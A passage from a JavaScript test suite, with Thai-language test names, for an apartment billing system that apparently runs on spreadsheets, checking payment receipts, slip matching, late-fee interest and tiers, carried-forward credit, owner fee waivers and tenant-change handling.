  check('ออกใหม่แทนใบที่ยกเลิก (ห้องเดียวกัน) บันทึก replacesDocNo', [rep2.ok, pays(x => x.id === rep2.data.payment.id)[0].replacesDocNo], [true, lpRow.docNo]);
  check('ออกแทนใบเดิมซ้ำอีกใบ → ปฏิเสธ (หนึ่งใบยกเลิก แทนได้ใบเดียว)', (r => [r.ok, /มีใบที่ออกแทนอยู่แล้ว/.test(r.error)])(rec({ room: '312', amount: 100, replacesDocNo: lpRow.docNo })), [false, true]);
  check('ผู้ดู: list ไม่เห็นผู้จ่าย/หมายเหตุ/รหัสรายรับ/ผู้ทำใน history', vs('billPay.list', {}).data.payments.every(x => x.payer === '' && x.note === '' && x.financeId === '' && x.history.every(h => h.by === '')), true);
  // กันยกเลิกเมื่อเครดิตถูกใช้ไปแล้ว
  const big = rec({ room: '316', amount: 50000, payDate: '2026-03-12' });
  mkInv('BI-e0301', '316', '2026-04', 30000, { lines: JSON.stringify([{ key: 'credit', kind: 'credit', label: 'เครดิตยกมา', detail: '', satang: -30000 }]) });
  check('เครดิตห้อง = เครดิตที่รับ − เครดิตที่ใช้ในบิลที่ออกแล้ว', outRoom('316') && outRoom('316').credit, 20000);
  const blocked = bs('billPay.cancel', { id: big.data.payment.id, reason: 'ทดสอบ' });
  check('เครดิตถูกใช้ไปแล้ว → ห้ามยกเลิกใบเสร็จ (เครดิตจะติดลบ) และไม่แตะอะไร', [blocked.ok, /เครดิต/.test(blocked.error), pays(x => x.id === big.data.payment.id)[0].status, finRows().some(f => f.id === pays(x => x.id === big.data.payment.id)[0].financeId)], [false, true, 'ยืนยันแล้ว', true]);
  bs('billInv.cancel', { id: 'BI-e0301', reason: 'ยกเลิกบิลที่ใช้เครดิต' });
  check('ยกเลิกบิลที่ใช้เครดิตก่อน แล้วยกเลิกใบเสร็จได้', bs('billPay.cancel', { id: big.data.payment.id, reason: 'ทดสอบ' }).ok, true);

  // ---- รายการ / ค้างชำระ ----
  const L = (p) => bs('billPay.list', p || {}).data.payments;
  check('list กรองตามห้อง/สถานะ/เดือน', [L({ room: '312' }).every(x => x.room === '312'), L({ status: 'รอตรวจ' }).every(x => x.status === 'รอตรวจ'), L({ month: '2026-04' }).every(x => String(x.payDate).slice(0, 7) === '2026-04'), L({ month: '2026-04' }).length > 0], [true, true, true, true]);
  check('list ผล allocations เป็นรายการ (ไม่ใช่ข้อความ JSON)', Array.isArray(L({ room: '311' })[0].allocations), true);
  const od = outRoom('315');
  check('outstanding: ห้องไม่มีค้าง = [] · มี field เครดิต/รอตรวจ/ค้างรวม', [od.invoices.length, typeof od.credit, typeof od.pending, od.outstanding], [0, 'number', 'number', 0]);
  mkInv('BI-e0401', '411', '2025-01', 70000, { dueDate: '2025-01-10' });
  const o3 = outRoom('411');
  check('บิลเลยกำหนด: วันเลยกำหนด > 0 และยอดรวมค้าง', [o3.invoices[0].daysOverdue > 300, o3.outstanding, o3.invoices[0].docNo.slice(0, 3)], [true, 70000, 'INV']);

  // ---- จับคู่สลิป (billPay.match) ----
  readRows_(SHEETS.BILL_ACCOUNTS).forEach(a => { if (a.isDefault === true) updateRow_(SHEETS.BILL_ACCOUNTS, a._row, Object.assign({}, a, { isDefault: false })); });
  insertRow_(SHEETS.BILL_ACCOUNTS, { id: 'ACC-e2', bank: 'ธนาคารสอง', accountName: 'บัญชีหลักทดสอบ', promptpayType: 'ไม่มี', isDefault: true });
  bs('billRoom.save', { rooms: ['511'], patch: { accountId: 'ACC-e1' } });
  mkInv('BI-e0501', '511', '2026-05', 123456, { issueDate: '2026-04-30', dueDate: '2026-05-10' });
  mkInv('BI-e0502', '512', '2026-05', 123456, { issueDate: '2026-04-30', dueDate: '2026-05-10' });
  mkInv('BI-e0503', '513', '2026-05', 123456, { issueDate: '2026-04-30', dueDate: '2026-05-10', status: 'ยกเลิก' });
  mkInv('BI-e0504', '514', '2026-05', 123456, { issueDate: '2026-04-30', dueDate: '2026-05-10', status: 'ร่าง', docNo: '' });
  const M = (p, as) => (as || bs)('billPay.match', Object.assign({ amount: 123456, payDate: '2026-05-08' }, p));
  const rooms_ = (r) => r.data.matches.map(m => m.room);
  check('match: ยอดตรงทุกห้องที่ค้างพอดี (ยกเลิก/ร่างไม่นับ) · ไม่ระบุบัญชี = ไม่กรอง', [M().ok, rooms_(M()), M().data.auto], [true, ['511', '512'], null]);
  check('match: ระบุบัญชี → เฉพาะห้องที่บัญชีตรง (ห้องไม่ตั้งบัญชีใช้บัญชีหลัก) · เจอใบเดียว = auto', [rooms_(M({ accountId: 'ACC-e1' })), M({ accountId: 'ACC-e1' }).data.auto.room, rooms_(M({ accountId: 'ACC-e2' })), M({ accountId: 'ACC-e2' }).data.auto.invId], [['511'], '511', ['512'], 'BI-e0502']);
  check('match: ผลมีเลขบิล เดือน คงเหลือ และธงบัญชีตรง', (m => [m.docNo, m.month, m.remaining, m.accountMatch])(M({ accountId: 'ACC-e1' }).data.matches[0]), ['INV202605000501', '2026-05', 123456, true]);
  check('match: ยอดไม่ตรง (ต่าง 1 สตางค์) → ไม่พบ', [rooms_(M({ amount: 123455 })), rooms_(M({ amount: 123457 }))], [[], []]);
  check('match: ช่วงวัน issueDate−7 ถึง dueDate+60 (รวมขอบ)', ['2026-04-22', '2026-04-23', '2026-07-09', '2026-07-10'].map(d => M({ payDate: d }).data.matches.length), [0, 2, 2, 0]);
  const pPart = rec({ room: '512', amount: 23456, payDate: '2026-05-09' });
  check('match: ใช้ยอดคงเหลือหลังแบ่งจ่าย (512 เหลือ 100000)', [rooms_(M()), rooms_(M({ amount: 100000 }))], [['511'], ['512']]);
  check('match: ยอด/วันที่ผิด → error · ผู้ดูเรียกได้ (ไม่ใช่คำสั่งเขียน)', [M({ amount: 0 }).ok, M({ amount: 10.5 }).ok, M({ payDate: 'xx' }).ok, M({ accountId: 'ไม่มี' }).ok, M({}, vs).ok, WRITE_ACTIONS.test('billPay.match'), MUTATING_ACTIONS.test('billPay.match')], [false, false, false, false, true, false, false]);

  // ---- สำรองข้อมูล ----
  check('BillPayments อยู่ในไฟล์สำรองบิลและรายการตารางที่ไม่ซิงก์', [billBackupDump_().sheets.BillPayments.length > 5, BILL_SHEETS.indexOf(SHEETS.BILL_PAYMENTS) >= 0, SYNC_SKIP.indexOf(SHEETS.BILL_PAYMENTS) >= 0], [true, true, true]);
  check('ไม่เปลี่ยน SCHEMA_VERSION', SCHEMA_VERSION, 10);
}
onCloudflare_ = _cfHost;

console.log('\n── 1e-2. ค่าปรับ + เครดิตยกมา + ยอดค้างเดิม ในร่างบิล ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const M = '2026-11', SRC = '2026-10', DUE = '2026-10-10', ROOM = '311';
  const dn = (iso) => billPayDayNum_(iso);
  const cl = (x) => Math.round(x * 1e6) / 1e6;
  const interest = (bal, days) => Math.ceil(cl(bal * 5 / 100 * days / 365));
  const interestSum = (segs) => Math.ceil(cl(segs.reduce((a, [bal, days]) => a + bal * 5 / 100 * days / 365, 0)));
  const G = () => bs('billInv.get', { month: M }).data;
  const DR = () => G().rooms.filter(r => r.room === ROOM)[0];
  const lateLine = (d) => d.lines.filter(l => l.key === 'late')[0];
  const creditLine = (d) => d.lines.filter(l => l.key === BILL_CREDIT_LINE_KEY)[0];
  const pays = () => readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.room === ROOM);
  const pay = (amount, payDate, confirm) => bs('billPay.record', { room: ROOM, payDate, amount, channel: 'เงินสด', confirm: confirm !== false });
  const reset = () => {
    readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.room === ROOM && String(r.month) === M && r.status === 'ออกแล้ว') bs('billInv.cancel', { id: r.id, reason: 'ล้างทดสอบ' }); });
    pays().forEach(r => { if (r.status === 'ยืนยันแล้ว') bs('billPay.cancel', { id: r.id, reason: 'ล้างทดสอบ' }); else if (r.status === 'รอตรวจ') bs('billPay.reject', { id: r.id, reason: 'ล้างทดสอบ' }); });
  };
  readRows_(SHEETS.BILL_PAYMENTS).forEach(r => { if (r.status === 'ยืนยันแล้ว' || r.status === 'รอตรวจ') updateRow_(SHEETS.BILL_PAYMENTS, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  readRows_(SHEETS.BILL_INVOICES).forEach(r => { if (r.status !== 'ยกเลิก') updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { status: 'ยกเลิก' })); });
  const setB = (v) => bs('billBuilding.save', { values: v });
  setB({ bill_issue_day: '31', bill_due_day: '10', bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม', bill_late_mode: 'ดอกเบี้ยผิดนัด', bill_late_interest: '5', bill_late_daily: '50', bill_late_cap: '0',
    bill_late_tiers: JSON.stringify([{ from: 1, to: 5, daily: '10' }, { from: 6, flat: '100' }]) });
  bs('billMeter.save', { entries: [{ room: ROOM, kind: 'ไฟ', month: SRC, type: 'ตั้งต้น', value: 5000, base: '' }, { room: ROOM, kind: 'ไฟ', month: SRC, type: 'ประจำเดือน', value: 5200, base: '' }] });

  const base = DR();
  check('ตั้งต้น: ห้อง 311 บิลเดือนหน้าพร้อมออก · ไม่มีบิลต้นทาง → ไม่มีค่าปรับ/เครดิต/ยอดค้างเดิม', [base.status, base.late, !!lateLine(base), !!creditLine(base), base.prevDue.length, base.prevDueText], ['พร้อมออก', null, false, false, 0, '']);
  const T0 = base.total, S0 = base.subtotal;
  const eff = G().issueDateIfToday;
  const srcRow = insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-L0001', month: SRC, room: ROOM, tenant: 'ผู้เช่า 311', status: 'ออกแล้ว', docNo: 'INV202610009001', issueDate: '2026-09-30', dueDate: DUE, lines: '[]', extras: '[]', note: '', subtotal: 400000, roundAdjust: 0, total: 400000, issuedBy: 'a', issuedAt: '2026-09-30T00:00:00.000Z', history: '[]', updatedAt: '2026-09-30T00:00:00.000Z' });
  const upTotal = (fee) => Math.ceil((S0 + fee) / 100) * 100;

  // ---- ยังไม่จ่าย: คิดถึงวันออกบิล ----
  const d1 = DR(), days1 = dn(eff) - dn(DUE), fee1 = interest(400000, days1);
  check('ยังไม่จ่าย: บรรทัดค่าปรับ (ดอกเบี้ย 5%/ปี) ป้ายมีเลขบิลต้นทางและจำนวนวัน', [lateLine(d1) && lateLine(d1).satang, lateLine(d1) && lateLine(d1).label, d1.late.days, d1.late.computedSatang], [fee1, 'ค่าปรับชำระล่าช้า บิล INV202610009001 (' + days1 + ' วัน)', days1, fee1]);
  check('ยอดบิลใหม่ = ยอดเดิม + ค่าปรับ (ปัดเป็นบาทเต็ม) · ไม่รวมยอดค้างเดิม', d1.total, upTotal(fee1));
  check('ยอดค้างเดิมแสดงเป็นข้อความ ไม่รวมในยอด', [d1.prevDue.map(x => [x.docNo, x.remaining]), d1.prevDueText], [[['INV202610009001', 400000]], 'มียอดค้างเดิม 4,000.00 บาท (INV202610009001)']);
  const docNow = bs('billInv.doc', { month: M, rooms: [ROOM] }).data.bills[0];
  check('เอกสารบิล (1d) มีข้อความยอดค้างเดิมให้แสดง', docNow.prevDue, d1.prevDueText);
  check('หน้าค้างชำระ: ค่าปรับโดยประมาณถึงวันนี้ ต่อบิลและรวมห้อง', (r => [r.invoices[0].lateFee, r.lateFeeEst])(bs('billPay.outstanding').data.rooms.filter(r => r.room === ROOM)[0]), [interest(400000, dn(todayIso_()) - dn(DUE)), interest(400000, dn(todayIso_()) - dn(DUE))]);

  // ---- จ่ายตรงเวลา / จ่ายช้า / แบ่งจ่าย ----
  const pOn = pay(400000, '2026-10-08');
  const d2 = DR();
  check('จ่ายครบก่อนครบกำหนด → ค่าปรับ 0 ไม่มีบรรทัด · ไม่มียอดค้างเดิม · ยอดเท่าตั้งต้น', [pOn.ok, !!lateLine(d2), d2.late.computedSatang, d2.prevDue.length, d2.total], [true, false, 0, 0, T0]);
  reset();
  pay(400000, '2026-10-15');
  const d3 = DR();
  check('จ่ายครบช้า 5 วัน → ค่าปรับถึงวันที่จ่ายครบ (ไม่ใช่ถึงวันออกบิล)', [lateLine(d3).satang, lateLine(d3).label, d3.late.paidOn], [interest(400000, 5), 'ค่าปรับชำระล่าช้า บิล INV202610009001 (5 วัน)', '2026-10-15']);
  reset();
  pay(100000, '2026-10-20');
  const d4 = DR(), feeP = interestSum([[400000, 10], [300000, dn(eff) - dn('2026-10-20')]]);
  check('แบ่งจ่าย (ยังไม่ครบ): ดอกเบี้ยคิดเป็นช่วงตามยอดคงเหลือจริง · ยอดค้างเดิมเหลือ 3,000', [lateLine(d4).satang, d4.prevDue[0].remaining], [feeP, 300000]);
  pay(300000, '2026-11-10');
  const d5 = DR();
  check('แบ่งจ่ายจนครบ: คิดถึงวันที่จ่ายครบ ช่วงที่ 2 ใช้ยอด 3,000', [lateLine(d5).satang, d5.late.days, d5.prevDue.length], [interestSum([[400000, 10], [300000, dn('2026-11-10') - dn('2026-10-20')]]), dn('2026-11-10') - dn(DUE), 0]);

  // ---- แบบรายวัน / ขั้นบันได / ปิดรายห้อง ----
  reset();
  setB({ bill_late_mode: 'รายวัน' });
  pay(400000, '2026-10-15');
  check('แบบรายวัน: 5 วัน × 50 บาท = 250 บาท', lateLine(DR()).satang, 25000);
  reset();
  check('แบบรายวัน: ยังไม่จ่าย → ติดเพดาน (วันในเดือนบิลต้นทาง 31 × 50 บาท)', lateLine(DR()).satang, Math.min((dn(eff) - dn(DUE)) * 5000, 31 * 5000));
  setB({ bill_late_mode: 'ขั้นบันได' });
  pay(400000, '2026-10-20');
  check('แบบขั้นบันได: 10 วัน = 5×10 บาท + เหมา 100 บาท = 150 บาท', lateLine(DR()).satang, 15000);
  reset();
  setB({ bill_late_mode: 'ดอกเบี้ยผิดนัด' });
  bs('billRoom.save', { rooms: [ROOM], patch: { lateFeeMode: 'ปิด' } });
  check('ห้องตั้งปิดค่าปรับ → ไม่มีค่าปรับแม้ค้าง · ค่าตั้งห้องมาก่อนค่าทั้งตึก', [DR().late, !!lateLine(DR())], [null, false]);
  bs('billRoom.save', { rooms: [ROOM], patch: { lateFeeMode: '' } });
  check('เลิกตั้งปิดแล้วกลับมาคิด', !!lateLine(DR()), true);
  check('ค่าปรับคิดจากบิลเดือนก่อน (X−1) ของห้องเดียวกันเท่านั้น: บิลเก่ากว่านั้นไม่ถูกคิด', (() => {
    insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-L0002', month: '2026-09', room: ROOM, status: 'ออกแล้ว', docNo: 'INV202609009002', issueDate: '2026-08-31', dueDate: '2026-09-10', lines: '[]', extras: '[]', total: 100000, subtotal: 100000, history: '[]', updatedAt: '2026-08-31T00:00:00.000Z', issuedAt: '2026-08-31T00:00:00.000Z' });
    const d = DR(); return [lateLine(d).label.indexOf('INV202610009001') > 0, d.prevDue.map(x => x.docNo).sort()];
  })(), [true, ['INV202609009002', 'INV202610009001']]);
  updateRow_(SHEETS.BILL_INVOICES, findRow_(SHEETS.BILL_INVOICES, 'BI-L0002')._row, Object.assign({}, findRow_(SHEETS.BILL_INVOICES, 'BI-L0002'), { status: 'ยกเลิก' }));

  // ---- ปัดเศษ ----
  setB({ bill_round_total: 'ปัดทุกรายการขึ้น' });
  const dr = DR();
  check('โหมดปัดทุกรายการ: บรรทัดค่าปรับถูกปัดขึ้นเป็นบาทเต็ม · ยอดเป็นบาทเต็ม', [lateLine(dr).satang, lateLine(dr).satang % 100, dr.total % 100], [Math.ceil(fee1 / 100) * 100, 0, 0]);
  setB({ bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม' });

  // ---- เจ้าของลด/ยกเว้นค่าปรับ ----
  const C = DR().late.computedSatang;
  const sl = (satang, as) => (as || bs)('billInv.setLate', { month: M, room: ROOM, satang });
  check('setLate: นับเป็นคำสั่งเขียน ต้องเป็นผู้แก้ไข (ผู้ดูทำไม่ได้)', [WRITE_ACTIONS.test('billInv.setLate'), MUTATING_ACTIONS.test('billInv.setLate'), sl(0, vs).ok], [true, true, false]);
  check('setLate: เพิ่มเกินที่คำนวณ/ติดลบ/ทศนิยม/ไม่ใช่ตัวเลข → ปฏิเสธ', [C + 1, -1, 1.5, 'abc'].map(v => sl(v).ok), [false, false, false, false]);
  sl(0);
  const dz = DR();
  check('ยกเว้นทั้งหมด: ไม่มีบรรทัดค่าปรับ · เก็บว่าคิดได้เท่าไร/เรียกเก็บ 0 · ไม่ปนในรายการเพิ่มของเจ้าของ · ยอดเท่าตั้งต้น', [!!lateLine(dz), dz.late.computedSatang, dz.late.appliedSatang, dz.late.reduced, dz.extras.length, dz.total], [false, C, 0, true, 0, T0]);
  check('ร่างเก็บการยกเว้นฝั่งเซิร์ฟเวอร์ (extras มี kind late)', JSON.parse(readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === ROOM && r.month === M && r.status === 'ร่าง')[0].extras).map(x => x.kind), ['late']);
  bs('billInv.saveDraft', { month: M, room: ROOM, extras: [{ kind: 'extra', label: 'ค่าซ่อม', amount: 10 }] });
  const dk = DR();
  check('แก้รายการเพิ่มอย่างอื่น → การยกเว้นค่าปรับยังอยู่ · รายการเพิ่มมี 1', [dk.late.appliedSatang, dk.extras.length, !!lateLine(dk)], [0, 1, false]);
  bs('billInv.saveDraft', { month: M, room: ROOM, extras: [] });
  const half = Math.floor(C / 2);
  sl(half);
  check('ลดค่าปรับบางส่วน → เรียกเก็บตามที่ลด', [lateLine(DR()).satang, DR().late.reduced], [half, true]);
  sl(C);
  check('ตั้งเท่ากับที่คำนวณ → เลิกการลด (ไม่มี entry ค้างในร่าง)', [DR().late.reduced, lateLine(DR()).satang, (rr => rr.length ? JSON.parse(rr[0].extras).length : 0)(readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === ROOM && r.month === M && r.status === 'ร่าง'))], [false, C, 0]);
  check('มีสลิปรอตรวจของห้อง → เตือนในร่าง', [pay(1000, '2026-11-01', false).ok, DR().warnings.some(w => /สลิปรอตรวจ/.test(w))], [true, true]);
  reset();

  // ---- ออกบิล: snapshot ----
  sl(half);
  const dI = DR();
  const is = bs('billInv.issue', { month: M, rooms: [ROOM], expect: { [ROOM]: dI.total } });
  const issued = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === ROOM && r.month === M && r.status === 'ออกแล้ว')[0];
  check('ออกบิลพร้อมค่าปรับที่ลดแล้ว: เก็บบรรทัดค่าปรับ (สำเนา) · extras ที่เก็บไม่มี entry พิเศษ', [is.data.results[0].ok, JSON.parse(issued.lines).filter(l => l.key === 'late').map(l => l.satang), JSON.parse(issued.extras).length], [true, [half], 0]);
  pay(400000, '2026-10-12');
  check('จ่ายบิลต้นทางหลังออกบิลใหม่ → บิลที่ออกแล้วไม่เปลี่ยน', [JSON.parse(readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === issued.id)[0].lines).filter(l => l.key === 'late').map(l => l.satang), readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === issued.id)[0].total], [[half], issued.total]);
  check('ยกเลิกบิลแล้วออกใหม่ → คิดค่าปรับใหม่ได้ (ตามการจ่ายล่าสุด: 2 วัน)', (bs('billInv.cancel', { id: issued.id, reason: 'ออกใหม่' }), lateLine(DR()).satang), interest(400000, 2));
  reset();

  // ---- เครดิตยกมา ----
  bs('billInv.saveDraft', { month: M, room: ROOM, extras: [] });
  pay(400000, '2026-10-08');
  pay(30000, '2026-10-30');
  const dc = DR();
  check('เครดิต 300 บาท → บรรทัด "เครดิตยกมา" ติดลบ หักจากยอดบิล · ยอดบิล = ตั้งต้น − 300', [creditLine(dc).satang, creditLine(dc).label, dc.creditApplied, dc.total], [-30000, 'เครดิตยกมา', 30000, T0 - 30000]);
  reset();
  pay(400000, '2026-10-08');
  pay(12345, '2026-10-30');
  const dc2 = DR();
  check('โหมดปัดเป็นบาทเต็ม: เครดิต 123.45 หักเป็นบาทเต็ม 123 · ยอดบิลเป็นบาทเต็ม · เศษ 45 สตางค์ยังเป็นเครดิตต่อ', [creditLine(dc2).satang, dc2.total % 100, dc2.credit, dc2.credit - dc2.creditApplied], [-12300, 0, 12345, 45]);
  setB({ bill_round_total: 'ไม่ปัด' });
  check('โหมดไม่ปัด: หักเต็มเศษสตางค์ 123.45', creditLine(DR()).satang, -12345);
  setB({ bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม' });
  reset();
  pay(400000, '2026-10-08');
  const big = pay(5000000, '2026-10-30');
  const dg = DR();
  check('เครดิตมากกว่ายอดบิล → หักเท่ายอดบิล ยอดเป็น 0 · พร้อมออก ไม่มีคำเตือนยอด 0 บาท', [creditLine(dg).satang, dg.total, dg.status, dg.warnings.length], [-T0, 0, 'พร้อมออก', 0]);
  const isg = bs('billInv.issue', { month: M, rooms: [ROOM], expect: { [ROOM]: 0 } });
  const gid = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === ROOM && r.month === M && r.status === 'ออกแล้ว')[0];
  check('บิลยอด 0 ออกได้ · นับเป็นชำระแล้ว (ไม่อยู่ในบิลค้าง) · เครดิตเหลือ 50,000 − ยอดบิล', [isg.ok, gid.total, bs('billPay.outstanding').data.rooms.filter(r => r.room === ROOM)[0].invoices.length, bs('billPay.outstanding').data.rooms.filter(r => r.room === ROOM)[0].credit], [true, 0, 0, 5000000 - T0]);
  const bigId = big.data.payment.id;
  const blk = bs('billPay.cancel', { id: bigId, reason: 'ทดสอบเครดิตถูกใช้' });
  check('เครดิตถูกใช้ในบิลที่ออกแล้ว → ห้ามยกเลิกใบเสร็จ · ใบเสร็จยังอยู่ · Finance ยังอยู่', [blk.ok, /เครดิต/.test(blk.error), pays().filter(r => r.id === bigId)[0].status, !!findRow_(SHEETS.FINANCE, pays().filter(r => r.id === bigId)[0].financeId)], [false, true, 'ยืนยันแล้ว', true]);
  bs('billInv.cancel', { id: gid.id, reason: 'ยกเลิกบิลที่ใช้เครดิต' });
  check('ยกเลิกบิลที่ใช้เครดิต → เครดิตกลับมา แล้วยกเลิกใบเสร็จได้', [bs('billPay.cancel', { id: bigId, reason: 'ทดสอบเครดิตถูกใช้' }).ok, pays().filter(r => r.id === bigId)[0].status], [true, 'ยกเลิก']);
  reset();
  // ---- รอบตรวจ: ปัดขึ้นครั้งเดียว / ไม่คิดเกินวันออกบิล / เตือนเมื่อค่าปรับที่ลดไว้ถูกล้าง ----
  {
    const cfgL = billInvLateCfg_(billBuildingValues_());
    const srcInv = findRow_(SHEETS.BILL_INVOICES, 'BI-L0001');
    const mk = (id, date) => ({ id, status: 'ยืนยันแล้ว', payDate: date, allocations: JSON.stringify([{ invId: 'BI-L0001', satang: 100000 }]) });
    const rows = [mk('P1', '2026-10-20'), mk('P2', '2026-10-25'), mk('P3', '2026-10-30'), mk('P4', '2026-11-05')].map((r, i) => Object.assign(r, { allocations: JSON.stringify([{ invId: 'BI-L0001', satang: 100000 }]) }));
    const raw = (400000 * 10 + 300000 * 5 + 200000 * 5 + 100000 * 6) * 5 / 100 / 365;
    const mid = billInvLateFor_(srcInv, 'ดอกเบี้ยผิดนัด', cfgL, rows, '2026-11-20');
    check('ดอกเบี้ยหลายช่วง: รวมไม่ปัดก่อน แล้วปัดขึ้นครั้งเดียว', mid.satang, Math.ceil(cl(raw)));
    const capped = billInvLateFor_(srcInv, 'ดอกเบี้ยผิดนัด', cfgL, [{ id: 'P9', status: 'ยืนยันแล้ว', payDate: '2026-10-30', allocations: JSON.stringify([{ invId: 'BI-L0001', satang: 400000 }]) }], '2026-10-20');
    check('จ่ายครบหลังวันออกบิล → คิดแค่ถึงวันออกบิล (10 วัน) ไม่ใช่ถึงวันที่จ่าย', [capped.satang, capped.days, capped.paidOn], [interest(400000, 10), 10, '']);
    reset();
    sl(Math.floor(C / 2));
    check('ก่อนเปลี่ยนบิลต้นทาง: การลดค่าปรับยังอยู่ ไม่มีคำเตือนล้าง', [lateLine(DR()).satang, DR().warnings.some(w => /ถูกล้าง/.test(w))], [Math.floor(C / 2), false]);
    updateRow_(SHEETS.BILL_INVOICES, findRow_(SHEETS.BILL_INVOICES, 'BI-L0001')._row, Object.assign({}, findRow_(SHEETS.BILL_INVOICES, 'BI-L0001'), { status: 'ยกเลิก' }));
    insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-L0003', month: SRC, room: ROOM, tenant: 'ผู้เช่า 311', status: 'ออกแล้ว', docNo: 'INV202610009003', issueDate: '2026-09-30', dueDate: DUE, lines: '[]', extras: '[]', note: '', subtotal: 400000, roundAdjust: 0, total: 400000, issuedBy: 'a', issuedAt: '2026-09-30T00:00:00.000Z', history: '[]', updatedAt: '2026-09-30T00:00:00.000Z' });
    const dw = DR();
    check('บิลต้นทางออกใหม่ → ค่าปรับที่เคยลดถูกล้าง และมีคำเตือน (ไม่หายเงียบ)', [lateLine(dw).satang, dw.warnings.some(w => /ค่าปรับที่เคยลด\/ยกเว้นถูกล้างเพราะบิลต้นทางออกใหม่/.test(w))], [lateLine(dw).satang === dw.late.computedSatang ? dw.late.computedSatang : -1, true]);
  }
  {
    bs('billInv.saveDraft', { month: M, room: ROOM, extras: [{ kind: 'carry', label: 'ยอดค้างเดิมกรอกเอง', amount: 10 }] });
    check('มีรายการ "ยอดค้างยกมา" ที่กรอกเอง + มีบิลเก่าค้างอยู่ → เตือนอาจเก็บซ้ำ', [DR().prevDue.length > 0, DR().warnings.some(w => /ระวังเก็บเงินซ้ำ/.test(w))], [true, true]);
    bs('billInv.saveDraft', { month: M, room: ROOM, extras: [] });
    check('ลบรายการยอดค้างยกมาแล้ว → ไม่มีคำเตือนนั้น', DR().warnings.some(w => /ระวังเก็บเงินซ้ำ/.test(w)), false);
  }
  check('ล้างข้อมูลทดสอบแล้ว ไม่มีเครดิต/ค้างเหลือในห้อง (ยกเว้นบิลต้นทางที่ยังไม่จ่าย)', [bs('billPay.outstanding').data.rooms.filter(r => r.room === ROOM)[0].credit, DR().creditApplied], [0, 0]);

  // ======== รอบตรวจข้ามเฟส: ผู้เช่า · QR ตามยอดคงเหลือ · Finance หลุด · ดอกเบี้ยทบ · เลข RC ========
  {
    const roomRow = () => findRow_(SHEETS.ROOMS, ROOM, 'room');
    const setTen = (t) => updateRow_(SHEETS.ROOMS, roomRow()._row, Object.assign({}, roomRow(), { tenant: t }));
    const OLD = roomRow().tenant, NEW = 'ผู้เช่าใหม่ทดสอบ';
    const out311 = () => bs('billPay.outstanding').data.rooms.filter(r => r.room === ROOM)[0];
    const W = /ห้องนี้เปลี่ยนผู้เช่า — ยอดค้าง\/เครดิตของผู้เช่าเดิมไม่ถูกนำมาคิด/;
    const invById = (id) => readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === id)[0];
    const payById = (id) => readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.id === id)[0];

    // ---- 1. ยอดค้าง/เครดิต/ค่าปรับ/การตัดบิล ผูกกับผู้เช่า ไม่ใช่ห้อง ----
    const d0 = DR();
    check('ผู้เช่าเดิม: มีค่าปรับ + ยอดค้างเดิม · ไม่มีคำเตือนเปลี่ยนผู้เช่า', [!!d0.late, d0.prevDue.length > 0, d0.warnings.some(w => W.test(w)), out311().tenantChanged], [true, true, false, false]);
    check('billTenantSame_: ตัดช่องว่างซ้ำ · ฝั่งว่างนับเป็นคนเดียวกัน', [billTenantSame_(' ก  ข ', 'ก ข'), billTenantSame_('', 'ก'), billTenantSame_('ก', ''), billTenantSame_('ก', 'ข')], [true, true, true, false]);
    setTen(NEW);
    const d1 = DR();
    check('เปลี่ยนผู้เช่า: บิลเก่าของผู้เช่าเดิมไม่ถูกคิดค่าปรับ/ยอดค้างเดิม · มีคำเตือน', [d1.late, !!lateLine(d1), d1.prevDue.length, d1.prevDueText, d1.warnings.some(w => W.test(w))], [null, false, 0, '', true]);
    const o1 = out311();
    check('หน้าจ่ายบิล: บิลผู้เช่าเดิมไม่นับเป็นค้างของผู้เช่าใหม่ · มีป้ายเตือน + รายการบิลเดิม', [o1.invoices.length, o1.outstanding, o1.lateFeeEst, o1.tenantChanged, W.test(o1.tenantWarning), o1.otherTenant.length > 0, o1.otherTenant[0].docNo], [0, 0, 0, true, true, true, 'INV202610009003']);
    const oldBefore = invById('BI-L0003');
    insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-A0002', month: '2026-09', room: ROOM, tenant: NEW, status: 'ออกแล้ว', docNo: 'INV202609009002', issueDate: '2026-09-01', dueDate: '2026-09-10', lines: '[]', extras: '[]', note: '', subtotal: 30000, roundAdjust: 0, total: 30000, issuedBy: 'a', issuedAt: '2026-09-01T00:00:00.000Z', history: '[]', updatedAt: '2026-09-01T00:00:00.000Z' });
    const pr = pay(40000, '2026-11-05');
    const prow = payById(pr.data.payment.id);
    check('ผู้เช่าใหม่จ่าย 400 บาท: ตัดบิลของตัวเอง (300) เท่านั้น ส่วนเกิน 100 เป็นเครดิต · ไม่ตัดบิลผู้เช่าเดิมที่เก่ากว่า',
      [prow.status, JSON.parse(prow.allocations).map(a => [a.invId, a.satang]), prow.creditAdded, prow.payer], ['ยืนยันแล้ว', [['BI-A0002', 30000]], 10000, NEW]);
    check('บิลผู้เช่าเดิมยังไม่ถูกจ่าย (ยอดชำระ 0) · เครดิตผู้เช่าใหม่ = 100 บาท · ไม่มีค่าปรับ/ยอดค้างที่ร่างบิล', [billPayPaidMap_(readRows_(SHEETS.BILL_PAYMENTS))['BI-L0003'] || 0, out311().credit, DR().credit, DR().late], [0, 10000, 10000, null]);
    // บิลเดือน M ที่ออกในนามผู้เช่าใหม่ใช้เครดิตของผู้เช่าใหม่ (ไม่ใช่เครดิตรวมห้อง)
    const dN = DR();
